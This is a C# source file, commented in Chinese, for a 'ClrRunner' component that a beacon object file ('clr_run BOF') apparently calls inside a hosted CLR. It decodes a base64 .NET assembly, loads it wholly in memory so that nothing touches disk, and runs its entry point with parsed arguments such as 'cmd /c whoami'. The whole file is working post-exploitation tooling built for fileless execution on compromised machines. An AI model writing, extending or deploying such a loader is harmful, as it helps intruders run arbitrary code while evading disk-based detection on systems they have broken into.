using System;
using System.Reflection;

namespace ClrRunner
{
    // 被 clr_run BOF 通过 ICLRRuntimeHost::ExecuteInDefaultAppDomain 调用：
    //   ClrRunner.Entry.Run("<base64 的 NET 程序集字节>|<命令行参数>")
    // 用 Assembly.Load(byte[]) 全程内存加载，不落盘。
    public static class Entry
    {
        // 支持引号：ParseArgs("-c \"cmd /c whoami\"") -> ["-c", "cmd /c whoami"]
        private static string[] SplitArgs(string s)
        {
            var list = new System.Collections.Generic.List<string>();
            if (s == null) return list.ToArray();
            var cur = new System.Text.StringBuilder();
            bool inq = false, has = false;
            foreach (char c in s)
            {
                if (c == '"') { inq = !inq; has = true; continue; }
                if (c == ' ' && !inq) { if (has || cur.Length > 0) { list.Add(cur.ToString()); cur.Clear(); has = false; } continue; }
                cur.Append(c); has = true;
            }
            if (cur.Length > 0 || has) list.Add(cur.ToString());
            return list.ToArray();
        }
        public static int Run(string arg)
        {
            if (string.IsNullOrEmpty(arg)) return 2;
            int sep = arg.IndexOf('|');
            string b64 = sep >= 0 ? arg.Substring(0, sep) : arg;
            string rest = sep >= 0 ? arg.Substring(sep + 1) : "";
            byte[] pe = Convert.FromBase64String(b64);
            Assembly asm = Assembly.Load(pe);
            MethodInfo ep = asm.EntryPoint;
            if (ep == null) return 3;
            string[] argv = SplitArgs(rest);
            object[] p = ep.GetParameters().Length == 0 ? null : (ep.GetParameters().Length == 1 ? new object[] { argv } : new object[] { argv, null });
            try { ep.Invoke(null, p); return 0; }
            catch (Exception e) { return 1; }
        }
    }
}
